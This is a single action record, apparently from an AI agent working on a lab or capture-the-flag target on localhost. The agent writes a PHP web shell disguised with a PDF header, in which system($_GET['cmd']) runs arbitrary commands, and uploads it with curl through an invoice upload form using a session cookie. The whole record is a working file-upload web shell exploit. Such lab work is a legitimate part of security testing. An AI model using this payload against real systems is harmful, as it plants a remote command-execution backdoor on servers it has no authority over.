# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/shell.php \u003c\u003c'EOF'\n%PDF-1.4\n\u003c?php echo \"SHELL_START\"; system($_GET['cmd']); echo \"SHELL_END\"; ?\u003e\nEOF\ncurl -s -b 'PHPSESSID=jvadef3p461hbm1hnd2ovi20mj' -F 'invoice=@/tmp/shell.php' -F 'submit=submit' 'http://127.0.0.1:32827/upload.php' -o /tmp/upload_resp.html -w '%{http_code}\\n'; cat /tmp/upload_resp.html | head -50","timeout":60},"identifier":"upload_webshell"}
```

